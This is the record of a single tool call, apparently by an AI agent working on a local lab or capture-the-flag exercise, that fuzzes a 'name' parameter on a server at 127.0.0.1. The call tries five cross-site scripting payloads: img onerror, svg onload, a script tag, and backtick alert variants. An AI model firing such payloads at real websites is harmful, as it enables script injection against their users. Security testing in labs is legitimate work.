# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"fuzztag":true,"keyword":"solution-text","max-requests":5,"url":"http://127.0.0.1:32810/page?name={{urlescape({{params(payload)}})}}","variables":{"payload":["\u003cimg src=x onerror=alert(\"XSS\")\u003e","\u003cimg src=x onerror=alert`XSS`\u003e","\u003cscript\u003ealert`XSS`\u003c/script\u003e","\u003csvg/onload=alert`XSS`\u003e","alert`XSS`"]}},"identifier":"xss_quote_variants"}
```

